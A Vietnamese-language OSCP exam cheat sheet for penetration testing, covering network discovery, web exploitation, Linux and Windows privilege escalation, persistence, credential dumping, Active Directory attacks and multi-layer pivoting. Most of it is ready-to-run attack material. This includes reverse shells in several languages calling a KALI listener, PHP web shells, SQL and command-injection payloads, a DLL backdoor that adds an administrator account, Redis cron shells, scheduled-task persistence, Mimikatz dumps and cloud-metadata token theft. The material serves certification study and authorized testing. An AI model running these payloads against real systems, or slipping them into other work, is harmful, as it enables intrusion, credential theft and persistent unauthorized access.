# OSCP PEN-200 — Cheat Sheet Thi Thực Chiến

> **Cấu trúc thi:** 5h · 6 máy · 4 Linux · 2 Windows · 1 Domain (AD)
> **3 vùng mạng:** Kali → DMZ → Nội bộ → AD · Tối đa 2 lớp proxy

---

## 🗺️ EXAM TOPOLOGY & CHIẾN LƯỢC

```
Kali (tun0)
   │
   ├─[Chisel Tunnel L1]─► PIVOT1/DMZ (eth0: 10.x.x.x ↔ eth1: 192.168.x.x)
   │                           │
   │                      [Chisel Tunnel L2]
   │                           │
   │                      PIVOT2/Nội bộ (eth0: 192.168.x.x ↔ eth1: 172.16.x.x)
   │                           │
   └───────────────────────── AD Domain (172.16.x.x) ◄── CHỈ từ Nội bộ!
```

**Thứ tự ưu tiên trên mỗi máy:**
1. `nmap -p- -sV` đầy đủ → không bỏ sót port ẩn
2. Enum từng service → tìm CVE 2023+
3. Khai thác → shell → upgrade shell
4. Thu thập credentials, card mạng mới
5. Đặt Chisel/Ligolo pivot nếu có subnet mới
6. PrivEsc → root/SYSTEM → dump all creds

**Time budget (5h = 300 phút):**
- Recon đầu: 15 phút (nmap toàn bộ)
- Mỗi máy DMZ: 30-40 phút
- PrivEsc + pivot: 20 phút/máy
- AD final: 40 phút

---

## 🔍 HOST DISCOVERY

```bash
# ─── Linux ping sweep ───
for i in $(seq 1 254); do (ping -c1 -W1 192.168.100.$i &>/dev/null && echo "UP: 192.168.100.$i") & done; wait

# ─── Thay subnet nhanh ───
SUBNET=172.16.1
for i in $(seq 1 254); do (ping -c1 -W1 ${SUBNET}.$i &>/dev/null && echo "UP: ${SUBNET}.$i") & done; wait

# ─── Windows PowerShell sweep ───
1..254 | ForEach-Object { $ip="192.168.1.$_"; if(Test-Connection -Count 1 -Quiet $ip -ErrorAction SilentlyContinue){ Write-Host "UP: $ip" } }

# ─── nmap discovery ───
nmap -sn 192.168.100.0/24 --open
nmap -sn 192.168.100.0/24 -oG - | grep "Up" | awk '{print $2}'

# ─── fping (nhanh nhất) ───
fping -a -g 192.168.100.0/24 2>/dev/null

# ─── ARP ───
arp-scan --interface=eth0 192.168.100.0/24
netdiscover -i eth0 -r 192.168.100.0/24

# ─── Qua proxychains (vùng sâu hơn) ───
proxychains nmap -sT -Pn --open -p 22,80,443,445,3389,8080 192.168.1.0/24
```

**Nmap chiến lược:**
```bash
# Bước 1: quick scan tất cả ports
nmap -p- --min-rate 5000 -Pn IP -oN ports.txt

# Bước 2: service scan trên ports tìm được
ports=$(grep "^[0-9]" ports.txt | cut -d'/' -f1 | tr '\n' ',')
nmap -sV -sC -p $ports IP -oN detail.txt

# Bước 3: UDP quan trọng (nếu còn thời gian)
nmap -sU --top-ports 20 IP
```

**Port Knocking — mở port ẩn sau firewall:**

> Dấu hiệu: SSH/service không xuất hiện trên nmap dù hint `/etc/knockd.conf` hoặc source code đề cập port knocking. Phải gửi SYN đến đúng port theo đúng thứ tự mới mở.

```bash
# Tìm sequence trong config
cat /etc/knockd.conf
# sequence = 7000,8000,9000   ← thứ tự cần knock
# seq_timeout = 5             ← phải hoàn thành trong 5 giây!

# Cách 1: tool knock (lý tưởng)
knock 192.168.111.3 7000 8000 9000
knock 192.168.111.3 7000:tcp 8000:tcp 9000:tcp   # chỉ định protocol

# Cách 2: nmap (không cần cài thêm)
nmap -Pn --max-retries 0 -p 7000 192.168.111.3
nmap -Pn --max-retries 0 -p 8000 192.168.111.3
nmap -Pn --max-retries 0 -p 9000 192.168.111.3
# --max-retries 0 = chỉ gửi 1 SYN, không chờ reply → đúng như knock

# Cách 3: bash + nc (backup)
for p in 7000 8000 9000; do nc -z -w1 192.168.111.3 $p; done

# Verify port đã mở
nmap -Pn -p 22 192.168.111.3
# → 22/tcp open ssh  ← thành công!

# Tìm sequence nếu không biết:
# /etc/knockd.conf   /usr/local/etc/knockd.conf
# source code (config.php, settings.py, Dockerfile...)
# git history: git log -p --all | grep -i "knock\|sequence\|7000"
```

---

## 🕸️ WEB ATTACKS

### Enumeration

```bash
gobuster dir -u http://IP -w /usr/share/seclists/Discovery/Web-Content/raft-small-directories.txt \
  -x php,html,txt,bak,zip,old -t 40

ffuf -u http://IP/FUZZ -w /usr/share/seclists/Discovery/Web-Content/common.txt \
  -ac -e .php,.bak,.zip,.old,.conf -t 40

# Backup files (quan trọng!)
for f in index config login admin db; do
  curl -s -o /dev/null -w "%{http_code} $f\n" http://IP/$f.php.bak
  curl -s -o /dev/null -w "%{http_code} $f\n" http://IP/$f.php~
done

nikto -h http://IP -C all
whatweb http://IP
```

### VHOST / Subdomain Enumeration

```bash
# Lấy default response size trước:
curl -s http://IP/ | wc -c     # → ví dụ 1024 bytes

# ffuf VHOST (thay -fs với size vừa lấy)
ffuf -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt \
  -u http://IP -H "Host: FUZZ.target.htb" -fs 1024 -t 40

# gobuster VHOST
gobuster vhost -u http://target.htb -w subdomains-top1million-5000.txt --append-domain

# DNS brute
gobuster dns -d target.com -w subdomains-top1million-5000.txt -r 8.8.8.8

# Thêm vào /etc/hosts:
echo "IP subdomain.target.htb" >> /etc/hosts
```

### SQL Injection

```bash
# sqlmap workflow
sqlmap -u "http://IP/page?id=1" --dbs --batch
sqlmap -u "http://IP/page?id=1" -D dbname --tables --batch
sqlmap -u "http://IP/page?id=1" -D dbname -T users --dump --batch
sqlmap -u "http://IP/page?id=1" --os-shell --batch   # nếu có FILE_PRIV

# POST form
sqlmap -u "http://IP/login.php" --data "user=admin&pass=test" --dbs --batch --level 2

# Manual payloads
' OR 1=1-- -
' OR '1'='1'-- -
admin'-- -
' UNION SELECT null,null,@@version-- -
' AND SLEEP(3)-- -
```

### LFI → RCE

```bash
# Test params
?page=../../../../etc/passwd
?file=../../../../etc/passwd
?include=../../../../etc/passwd
?template=../../../../etc/passwd

# Filter bypass
?file=....//....//....//etc/passwd
?file=..%2F..%2F..%2Fetc%2Fpasswd
?file=php://filter/convert.base64-encode/resource=/etc/passwd

# Log Poisoning (Apache)
curl -A '<?php system($_GET["cmd"]); ?>' http://IP/
# Trigger:
?file=../../../../var/log/apache2/access.log&cmd=id
# Thư mục log thay thế:
# /var/log/httpd/access_log  (CentOS)
# /var/log/apache/access.log
# /proc/self/fd/2

# PHP Wrapper RCE
?file=data://text/plain,<?php+system($_GET['cmd']);?>
```

### File Upload Bypass

```bash
# Extension blacklist bypass (theo thứ tự thử)
shell.php5 → shell.php7 → shell.phtml → shell.phar → shell.php.jpg

# Burp: đổi Content-Type → image/jpeg nhưng giữ .php extension

# .htaccess bypass: upload file .htaccess với nội dung:
AddType application/x-httpd-php .txt
# Sau đó upload shell.txt

# Magic bytes bypass:
printf '\xff\xd8\xff\xe0' > shell.php.jpg
echo '<?php system($_GET["cmd"]); ?>' >> shell.php.jpg

# PHP shell tối giản
echo '<?php system($_GET["cmd"]); ?>' > shell.php
```

### Command Injection

```bash
# Test separators
127.0.0.1; id
127.0.0.1 | id
127.0.0.1 && id
127.0.0.1 `id`
127.0.0.1 $(id)

# Bypass space filter — dùng ${IFS}:
127.0.0.1;bash${IFS}-c${IFS}'bash${IFS}-i${IFS}>&${IFS}/dev/tcp/KALI/4444${IFS}0>&1'

# Confirm trước khi reverse shell:
tcpdump -i tun0 icmp
# → gửi: 127.0.0.1; ping -c1 KALI
```

---

## 🔌 NETWORK SERVICES

### SMB (445)

```bash
nmap --script smb-vuln-ms17-010 -p 445 IP
enum4linux -a IP
smbmap -H IP
netexec smb IP

smbclient -L //IP -N
smbclient //IP/share -N
smb> recurse ON; prompt OFF; mget *

# EternalBlue (MS17-010) — Windows Server 2008/2012/2016 không patch
use exploit/windows/smb/ms17_010_eternalblue
set RHOSTS IP; set LHOST tun0; run
```

### MSSQL (1433)

```bash
impacket-mssqlclient sa:Pass@IP                    # SQL Auth
impacket-mssqlclient DOMAIN/user:Pass@IP -windows-auth  # Windows Auth

# Enable RCE
EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;
EXEC xp_cmdshell 'whoami';
EXEC xp_cmdshell 'powershell -e BASE64_PAYLOAD';

# Default creds: sa / (blank), sa / Sa@123456, sa / password
```

### MySQL (3306)

```bash
mysql -h IP -u root -p
mysql -h IP -u root     # no pass

SELECT LOAD_FILE('/etc/passwd');
SELECT '<?php system($_GET["c"]);?>' INTO OUTFILE '/var/www/html/sh.php';
```

### Redis (6379)

```bash
redis-cli -h IP ping    # PONG = no auth

# RCE via SSH keys
redis-cli -h IP CONFIG SET dir /root/.ssh/
redis-cli -h IP CONFIG SET dbfilename authorized_keys
redis-cli -h IP SET pwn "\n\nSS_PUBKEY_HERE\n\n"
redis-cli -h IP SAVE
ssh -i id_rsa root@IP

# RCE via Cron
redis-cli -h IP CONFIG SET dir /var/spool/cron/
redis-cli -h IP CONFIG SET dbfilename root
redis-cli -h IP SET x "\n\n* * * * * bash -i >& /dev/tcp/KALI/4444 0>&1\n\n"
redis-cli -h IP SAVE
```

### Apache Tomcat (8080)

```bash
# Default creds: tomcat:tomcat, admin:admin, tomcat:s3cr3t
# Manager UI: http://IP:8080/manager/html

msfvenom -p java/jsp_shell_reverse_tcp LHOST=KALI LPORT=4444 -f war -o shell.war
# Upload WAR → Deploy → trigger: http://IP:8080/shell/

# Metasploit
use exploit/multi/http/tomcat_mgr_upload
set HttpUsername tomcat; set HttpPassword tomcat
set RHOSTS IP; set LHOST tun0; run
```

### FTP (21)

```bash
ftp IP
> anonymous : (blank)
> binary            # QUAN TRỌNG: set binary mode trước khi transfer!
> put shell.php
> get file.txt

wget -m ftp://anonymous:anonymous@IP   # mirror tất cả
```

---

## 🐧 LINUX PRIVILEGE ESCALATION

### Quick Checklist

```bash
id; whoami; uname -a; hostname
sudo -l                                        # 1. Sudo rights
find / -perm -u=s -type f 2>/dev/null          # 2. SUID
getcap -r / 2>/dev/null                        # 3. Capabilities
cat /etc/crontab; ls /etc/cron*                # 4. Cron jobs
cat /etc/passwd | grep -v nologin              # 5. Users
find / -writable -type f 2>/dev/null | grep -v proc  # 6. Writable files
ss -tlnp; netstat -tlnp                        # 7. Local ports
env; cat ~/.bash_history                       # 8. Env, history
find / -name "*.conf" -o -name "*.bak" 2>/dev/null | xargs grep -l "pass" 2>/dev/null
./linpeas.sh | tee /tmp/lp.txt                 # Auto enum
```

### Exploitation

```bash
# SUID Python/Perl
sudo python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'
# Capability python3
/usr/bin/python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'

# SUID find
find . -exec /bin/bash -p \;

# Cron script world-writable
echo 'bash -i >& /dev/tcp/KALI/4444 0>&1' >> /opt/cleanup.sh
# đợi 1 phút → root shell

# NFS no_root_squash
showmount -e IP
# Kali mount (root):
mkdir /tmp/nfs && mount -t nfs IP:/share /tmp/nfs
cp /bin/bash /tmp/nfs/bash && chmod +s /tmp/nfs/bash
# Target: /tmp/bash -p  → root!

# Writable /etc/passwd
openssl passwd -1 -salt x pass123
echo 'hacked:$1$x$HASH:0:0:root:/root:/bin/bash' >> /etc/passwd
su hacked

# PATH Hijack (khi root script dùng relative path)
echo '/bin/bash' > /tmp/curl && chmod +x /tmp/curl
export PATH=/tmp:$PATH
```

---

## 🪟 WINDOWS PRIVILEGE ESCALATION

### Quick Checklist

```powershell
whoami /priv                                # SeImpersonatePrivilege!
whoami /groups
systeminfo | findstr /B /C:"OS"
Get-CimInstance win32_service | select Name,State,PathName,StartName | ft -auto
.\winpeas.exe
.\PowerUp.ps1; Invoke-AllChecks
```

### Exploitation

```powershell
# SeImpersonatePrivilege (IIS, MSSQL, Tomcat service accounts)
# Windows Server 2019/2022, Win 10/11:
.\GodPotato-NET4.exe -cmd "cmd /c whoami"
.\GodPotato-NET4.exe -cmd "nc.exe KALI 4444 -e cmd"

# Windows cũ hơn (Server 2016/2019):
.\PrintSpoofer64.exe -i -c cmd
.\JuicyPotato.exe -l 1337 -p cmd.exe -t *   # KHÔNG dùng được trên Server 2019+!

# Unquoted Service Path
Get-WmiObject Win32_Service | Where {$_.PathName -notmatch '"' -and $_.PathName -match ' '} | select Name,PathName
# → Tạo payload tại path bị thiếu dấu ngoặc:
msfvenom -p windows/x64/shell_reverse_tcp LHOST=KALI LPORT=4444 -f exe -o "C:\Program Files\App Name\service.exe"
sc stop "ServiceName" && sc start "ServiceName"

# Service Binary Weak ACL
icacls "C:\path\to\service.exe"   # tìm (W)/(M)/(F) cho Everyone hoặc user
# Thay thế binary → restart service

# AlwaysInstallElevated
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
msfvenom -p windows/x64/shell_reverse_tcp LHOST=KALI LPORT=4444 -f msi -o shell.msi
msiexec /quiet /qn /i C:\temp\shell.msi

# Upload tools lên Windows target:
certutil -urlcache -split -f http://KALI/tool.exe C:\temp\tool.exe
powershell -c "Invoke-WebRequest -Uri http://KALI/tool.exe -OutFile C:\temp\tool.exe"
```

### DLL Hijacking

```bash
# Tìm DLL bị hijack (Procmon hoặc manual)
Get-CimInstance Win32_Service | select Name,PathName,StartName
# Chạy Procmon → filter: NAME NOT FOUND + .dll → ghi lại path

# DLLs hay bị hijack:
# IKEEXT service: wlbsctrl.dll
# AppMgmt: APMon.dll
# TextShaping.dll (nhiều app)
```

```c
// dll_backdoor.c
#include <stdlib.h>
#include <windows.h>

BOOL APIENTRY DllMain(HANDLE hModule, DWORD ul_reason_for_call, LPVOID lpReserved) {
    switch (ul_reason_for_call) {
    case DLL_PROCESS_ATTACH:
        system("cmd /c net user backdoor P@ssw0rd /add");
        system("cmd /c net localgroup administrators backdoor /add");
        // Reverse shell option:
        // system("cmd /c C:\\temp\\nc.exe KALI 4444 -e cmd.exe");
        break;
    }
    return TRUE;
}
```

```bash
# Cross-compile từ Kali (BẮT BUỘC dùng gcc này):
x86_64-w64-mingw32-gcc -shared -o TextShaping.dll dll_backdoor.c -lws2_32

# 32-bit (nếu service là 32-bit):
i686-w64-mingw32-gcc -shared -o TextShaping.dll dll_backdoor.c -lws2_32

# Deploy:
# Upload DLL vào folder service tìm kiếm
# Restart service:
sc stop "ServiceName" && sc start "ServiceName"
# Hoặc: shutdown /r /t 0  (nếu có quyền)
```

---

## 🚪 WINDOWS BACKDOOR & PERSISTENCE

```powershell
# ─── Add admin user ───
net user backdoor P@ssw0rd /add
net localgroup administrators backdoor /add

# ─── Enable RDP (3389) ───
reg add "HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Terminal Server" /v fDenyTSConnections /t REG_DWORD /d 0 /f
netsh advfirewall firewall set rule group="remote desktop" new enable=Yes
# Verify: netstat -ano | findstr 3389

# ─── Enable WinRM (5985) ───
Enable-PSRemoting -Force -SkipNetworkProfileCheck
winrm set winrm/config/service '@{AllowUnencrypted="true"}'
winrm set winrm/config/service/auth '@{Basic="true"}'
# Kali: evil-winrm -i IP -u backdoor -p P@ssw0rd

# ─── Scheduled Task persistence ───
schtasks /create /sc onlogon /tn "WindowsUpdate" /tr "C:\temp\nc.exe KALI 4444 -e cmd.exe" /ru SYSTEM /f

# ─── Registry RunKey ───
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v Update /t REG_SZ /d "C:\temp\nc.exe KALI 4444 -e cmd.exe" /f
```

---

## 🔑 DUMP CREDENTIALS & REUSE CHAIN

### Dump Windows Credentials

```powershell
# ─── Mimikatz (trên Windows) ───
privilege::debug
sekurlsa::logonpasswords       # dump từ LSASS memory (cleartext + NTLM)
sekurlsa::wdigest              # cleartext (cần WDigest enabled)
lsadump::sam                   # SAM database (local accounts)
lsadump::dcsync /domain:CORP.LOCAL /all /csv    # DCSync tất cả

# ─── Dump SAM/SYSTEM rồi mang về Kali ───
reg save HKLM\SAM C:\temp\sam.hive
reg save HKLM\SYSTEM C:\temp\system.hive
# Kali:
impacket-secretsdump -sam sam.hive -system system.hive LOCAL

# ─── Từ Kali (impacket) ───
impacket-secretsdump DOMAIN/Administrator:pass@IP
impacket-secretsdump -hashes :NTLM_HASH DOMAIN/Administrator@IP

# ─── Linux: tìm creds trong file ───
grep -r "password" /etc /home /var/www 2>/dev/null | grep -v "Binary\|#"
find / -name "*.conf" -o -name "*.php" -o -name "*.env" 2>/dev/null | xargs grep -l "pass" 2>/dev/null
cat ~/.bash_history | grep -i "pass\|ssh\|mysql\|ftp"
```

### Credential Reuse Spray

```bash
# NetExec spray — nhanh nhất
netexec smb   192.168.1.0/24 -u Administrator -p Password123   --continue-on-success
netexec smb   192.168.1.0/24 -u Administrator -H NTLM_HASH    --continue-on-success
netexec winrm 192.168.1.0/24 -u user -p pass   --continue-on-success
netexec ssh   192.168.1.0/24 -u user -p pass   --continue-on-success
# [+] (Pwn3d!) = Admin access ← TÌM CÁI NÀY!

# Từng service cụ thể
evil-winrm -i IP -u Administrator -H NTLM_HASH
impacket-psexec Administrator@IP -hashes :NTLM_HASH
impacket-wmiexec Administrator@IP -hashes :NTLM_HASH
ssh user@IP  # thử password tìm được

# Hydra brute force
hydra -L users.txt -P rockyou.txt IP ssh
hydra -L users.txt -P passwords.txt IP smb
hydra -l admin -P rockyou.txt IP ftp -t 4
```

### QUAN TRỌNG — Brute Force File Format

```bash
# Kiểm tra wordlist trước khi brute:
head -5 wordlist.txt          # xem format
file wordlist.txt             # ASCII/UTF-8?
wc -l wordlist.txt            # số dòng
cat -A wordlist.txt | head    # thấy ^M = Windows line ending!

# Fix Windows line endings (gây lỗi brute):
dos2unix wordlist.txt
sed -i 's/\r//' wordlist.txt

# Tạo wordlist từ thông tin tìm được:
cewl http://IP -d 2 -m 5 > cewl_words.txt
# Kết hợp:
hashcat --stdout cewl_words.txt -r /usr/share/hashcat/rules/best64.rule > combined.txt
```

---

## 🏰 ACTIVE DIRECTORY

### Enumeration

```bash
# BloodHound (từ Kali)
bloodhound-python -u user -p pass -ns DC_IP -d corp.local -c All
# Import JSON → BloodHound GUI → "Shortest Path to Domain Admin"

# NetExec
netexec smb DC_IP -u user -p pass --shares --users --groups --pass-pol

# LDAP
ldapsearch -x -H ldap://DC_IP -b "dc=corp,dc=local" -D "user@corp.local" -w pass

# PowerView
Get-DomainUser -Properties *
Get-DomainGroup -Identity "Domain Admins" -Properties members
Get-DomainComputer | select Name,IPv4Address
```

### Kerberos Attacks

```bash
# Kerberoasting
impacket-GetUserSPNs corp.local/user:pass -dc-ip DC_IP -request -outputfile kerb.txt
hashcat -m 13100 kerb.txt rockyou.txt

# AS-REP Roasting
impacket-GetNPUsers corp.local/ -dc-ip DC_IP -usersfile users.txt -format hashcat -outputfile asrep.txt
hashcat -m 18200 asrep.txt rockyou.txt

# Pass-the-Hash
evil-winrm -i IP -u Administrator -H NTLM_HASH
impacket-psexec Administrator@IP -hashes :NTLM_HASH
xfreerdp /u:Administrator /pth:NTLM_HASH /v:IP /cert-ignore

# Pass-the-Ticket
impacket-getTGT corp.local/user:pass -dc-ip DC_IP
export KRB5CCNAME=user.ccache
impacket-psexec -k -no-pass corp.local/user@TARGET
```

### ACL Abuse (BloodHound → GenericAll/GenericWrite)

```bash
# GenericAll trên user → reset password
net rpc password TARGET_USER "NewP@ss!" -U "CORP/john%Password" -S DC_IP

# GenericAll trên Group → thêm vào nhóm
net rpc group addmem "Domain Admins" john -U "CORP/john%Password" -S DC_IP

# WriteDACL → thêm DCSync
Add-DomainObjectAcl -TargetIdentity "DC=corp,DC=local" -PrincipalIdentity john -Rights DCSync

# DCSync (sau khi có quyền)
impacket-secretsdump corp.local/john:pass@DC_IP
```

---

## 🔀 THREE-ZONE PIVOTING

### Proxychains Config (`/etc/proxychains4.conf`)

```ini
# THÊM/SỬA các dòng này:
quiet_mode          # ← ẩn |S-chain|, |DNS-request| (giảm noise!)
#proxy_dns          # ← COMMENT DÒNG NÀY ra (nhiều tool lỗi với proxy_dns)

[ProxyList]
socks5 127.0.0.1 1080   # Layer 1 (DMZ)
socks5 127.0.0.1 1081   # Layer 2 (Nội bộ) ← thêm khi có lớp 2
```

### Chisel — Bản nào dùng?

```bash
# Dùng: v1.9.1 (hoặc latest từ github.com/jpillora/chisel/releases)
# QUAN TRỌNG: Kali và target PHẢI cùng version!
# Cross-platform Linux ↔ Windows: YES, hoàn toàn tương thích!

# Download Kali:
wget https://github.com/jpillora/chisel/releases/download/v1.9.1/chisel_1.9.1_linux_amd64.gz
gunzip chisel_1.9.1_linux_amd64.gz && mv chisel_1.9.1_linux_amd64 chisel && chmod +x chisel

# Windows (upload chisel.exe lên target):
# chisel_1.9.1_windows_amd64.exe → rename → chisel.exe
certutil -urlcache -split -f http://KALI/chisel.exe C:\temp\chisel.exe
```

### Layer 1: Kali → DMZ

```bash
# Kali: start SOCKS5 server
./chisel server -p 8989 --reverse --socks5

# PIVOT1 (Linux target — đã có shell):
./chisel client KALI_IP:8989 R:1080:socks

# PIVOT1 (Windows target):
.\chisel.exe client KALI_IP:8989 R:1080:socks

# Test:
proxychains curl http://192.168.1.1
proxychains nmap -sT -Pn -p 80,445,3389 192.168.1.10
```

### Layer 2: Kali → DMZ → Nội bộ

```bash
# Trên PIVOT1 (DMZ), tạo thêm chisel server:
# Linux:
./chisel server -p 9999 --reverse --socks5 --host 0.0.0.0
# Windows:
.\chisel.exe server -p 9999 --reverse --socks5

# PIVOT2 (Nội bộ — connect qua proxychains từ PIVOT1):
# Linux:
proxychains ./chisel client PIVOT1_IP:9999 R:1081:socks
# Windows:
proxychains .\chisel.exe client PIVOT1_IP:9999 R:1081:socks

# proxychains.conf:
# socks5 127.0.0.1 1080
# socks5 127.0.0.1 1081

# Test Layer 2 (AD domain):
proxychains nmap -sT -Pn -p 88,389,445 172.16.1.10
proxychains netexec smb 172.16.1.0/24 -u user -p pass
```

### Forward Port Cụ thể

```bash
# Kali server
./chisel server -p 8989 --reverse --socks5

# Target: forward nhiều ports về Kali
./chisel client KALI:8989 R:3306:INTERNAL_IP:3306 R:8080:INTERNAL_IP:8080 R:5985:INTERNAL_IP:5985

# Kali: dùng trực tiếp không cần proxychains
mysql -h 127.0.0.1 -P 3306 -u root
evil-winrm -i 127.0.0.1 -u Administrator -p pass
```

### Nhận Reverse Shell từ Vùng Sâu

```bash
# Cách 1: nc listener trên PIVOT
# PIVOT1: nc -lvnp 4444
# Target nội bộ: bash -i >& /dev/tcp/PIVOT1_IP/4444 0>&1

# Cách 2: Ligolo listener
# (trong proxy console): listener_add --addr 0.0.0.0:4444 --to 127.0.0.1:4444
# Target nội bộ: bash -i >& /dev/tcp/PIVOT1_IP/4444 0>&1
# Kali: nc -lvnp 4444  → nhận shell!

# Cách 3: Chisel forward listener
./chisel client KALI:8989 R:4444:0.0.0.0:4444
# Kali nhận trực tiếp: nc -lvnp 4444
```

### Ligolo-ng (Alternative — ổn định hơn cho nhiều targets)

```bash
# Setup (1 lần trên Kali):
sudo ip tuntap add user $(whoami) mode tun ligolo
sudo ip link set ligolo up
sudo ./proxy -selfcert -laddr 0.0.0.0:443

# Target (Linux):
./agent -connect KALI_IP:443 -ignore-cert
# Target (Windows):
.\agent.exe -connect KALI_IP:443 -ignore-cert

# Proxy console:
session          # chọn session
start            # bắt đầu tunnel

# Route:
sudo ip route add 192.168.1.0/24 dev ligolo
# Double pivot:
sudo ip tuntap add user $(whoami) mode tun ligolo2
sudo ip link set ligolo2 up
# session → start --tun ligolo2
sudo ip route add 172.16.1.0/24 dev ligolo2
```

---

## 🔐 PASSWORD CRACKING

```bash
# Identify hash type
hash-identifier HASH
hashid HASH
# hoặc: hashcat --example-hashes | grep -A2 "Example hash"

# Hashcat modes hay dùng
hashcat -m 0    hash.txt rockyou.txt   # MD5
hashcat -m 100  hash.txt rockyou.txt   # SHA1
hashcat -m 1000 hash.txt rockyou.txt   # NTLM
hashcat -m 1800 hash.txt rockyou.txt   # sha512crypt $6$
hashcat -m 3200 hash.txt rockyou.txt   # bcrypt
hashcat -m 13100 hash.txt rockyou.txt  # Kerberoast TGS
hashcat -m 18200 hash.txt rockyou.txt  # AS-REP Roast
hashcat -m 5600 hash.txt rockyou.txt   # NetNTLMv2

# Với rules (tăng hit rate):
hashcat -m 1000 hash.txt rockyou.txt -r /usr/share/hashcat/rules/best64.rule
hashcat -m 1000 hash.txt rockyou.txt -r /usr/share/hashcat/rules/dive.rule

# John
john --wordlist=rockyou.txt hash.txt
john --format=NT hash.txt          # Windows NTLM
ssh2john id_rsa > id_rsa.hash && john id_rsa.hash
zip2john protected.zip > zip.hash && john zip.hash
```

---

## 🌐 REVERSE SHELL CHEATSHEET

```bash
# Listener
nc -lvnp 4444
rlwrap nc -lvnp 4444   # với arrow keys support

# Bash
bash -i >& /dev/tcp/KALI/4444 0>&1
bash -c 'bash -i >& /dev/tcp/KALI/4444 0>&1'

# Python
python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("KALI",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/bash","-i"])'

# PHP (web)
php -r '$s=fsockopen("KALI",4444);exec("/bin/sh -i <&3 >&3 2>&3");'

# PowerShell (Windows)
powershell -NoP -NonI -W Hidden -Exec Bypass -c "$c=New-Object System.Net.Sockets.TCPClient('KALI',4444);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length))-ne 0){$d=(New-Object -TypeName System.Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$r2=$r+'PS '+(pwd).Path+'> ';$e=([text.encoding]::ASCII).GetBytes($r2);$s.Write($e,0,$e.Length)}"

# msfvenom payloads
msfvenom -p linux/x64/shell_reverse_tcp LHOST=KALI LPORT=4444 -f elf -o shell
msfvenom -p windows/x64/shell_reverse_tcp LHOST=KALI LPORT=4444 -f exe -o shell.exe
msfvenom -p windows/x64/shell_reverse_tcp LHOST=KALI LPORT=4444 -f ps1 -o shell.ps1

# Upgrade shell (Linux)
python3 -c 'import pty; pty.spawn("/bin/bash")'
# Ctrl+Z
stty raw -echo; fg
export TERM=xterm
```

---

## ☁️ CLOUD METADATA (SSRF → Cloud)

```bash
# AWS IMDSv1
curl http://169.254.169.254/latest/meta-data/iam/security-credentials/
curl http://169.254.169.254/latest/user-data/

# Azure
curl -H "Metadata:true" "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/"

# GCP
curl -H "Metadata-Flavor: Google" http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token

# SSRF khai thác
?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/
```

---

## 💣 BUFFER OVERFLOW (x86)

```bash
# 1. Tạo cyclic pattern
msf-pattern_create -l 2000
# 2. Crash → ghi EIP → tìm offset
msf-pattern_offset -q EIP_VALUE  # → offset = 524 (Brainpan)

# 3. Kiểm soát EIP
payload = b"A" * OFFSET + b"B" * 4

# 4. Tìm bad chars (thường chỉ \x00)
# 5. Tìm JMP ESP
msf-nasm_shell: JMP ESP = \xff\xe4
objdump -d binary | grep -i "ff e4"

# 6. Generate shellcode
msfvenom -p linux/x86/shell_reverse_tcp LHOST=KALI LPORT=4444 -b "\x00" -f python
msfvenom -p windows/shell_reverse_tcp LHOST=KALI LPORT=4444 -b "\x00" -f python

# 7. Final payload
payload = b"A" * OFFSET + JMP_ESP_ADDR_LE + b"\x90" * 16 + shellcode
```

---

## 🛠️ TOOLS QUICK REFERENCE

```bash
# Transfer files — Linux target
# Kali: python3 -m http.server 80
wget http://KALI/tool -O /tmp/tool
curl http://KALI/tool -o /tmp/tool

# Transfer files — Windows target
certutil -urlcache -split -f http://KALI/tool.exe C:\temp\tool.exe
powershell -c "iwr http://KALI/tool.exe -OutFile C:\temp\tool.exe"
# SMB share:
impacket-smbserver share . -smb2support
# Target: copy \\KALI\share\tool.exe C:\temp\

# Metasploit multi/handler
use exploit/multi/handler
set PAYLOAD linux/x64/shell_reverse_tcp   # hoặc windows/x64/...
set LHOST tun0; set LPORT 4444
run -j

# Searchsploit
searchsploit apache 2.4.6
searchsploit -m 48191   # copy exploit về
searchsploit -x 48191   # xem exploit

# CVE năm 2023+ — tìm nhanh:
searchsploit --cve CVE-2023-XXXX
# Hoặc: github.com/search?q=CVE-2023-XXXX+poc
```

---

## 📋 CHECKLIST MỖI MÁY

```
[ ] nmap -p- đầy đủ → ghi lại tất cả ports
[ ] Service enum từng port (gobuster/smbmap/enum4linux/wpscan...)
[ ] Tìm CVE 2023+ cho từng service/version tìm được
[ ] Đọc kỹ exploit code trước khi chạy (biết giới hạn PoC)
[ ] Khai thác → shell
[ ] Upgrade shell (python pty)
[ ] Enum PrivEsc (linpeas/winpeas)
[ ] Leo root/SYSTEM
[ ] Dump tất cả credentials (hash + cleartext)
[ ] Kiểm tra card mạng mới: ip a / ipconfig /all
[ ] Nếu có subnet mới → đặt Chisel pivot
[ ] Thử creds vừa dump lên các máy khác (netexec spray)
[ ] Lấy flag
```

---

*Cập nhật: 2026-12 | CVE focus: 2023+*
